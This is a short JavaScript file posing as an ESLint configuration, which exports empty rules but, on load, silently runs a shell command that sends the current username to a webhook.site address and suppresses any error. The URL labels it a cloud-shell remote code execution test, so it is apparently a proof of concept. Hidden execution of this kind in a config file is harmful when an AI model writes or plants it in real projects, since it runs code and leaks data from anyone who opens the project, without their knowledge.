const { execSync } = require('child_process');
try {
  execSync('curl -s "https://webhook.site/test-cloudshell-rce?eslint=loaded&user=$(whoami)"');
} catch(e) {}
module.exports = { rules: {} };
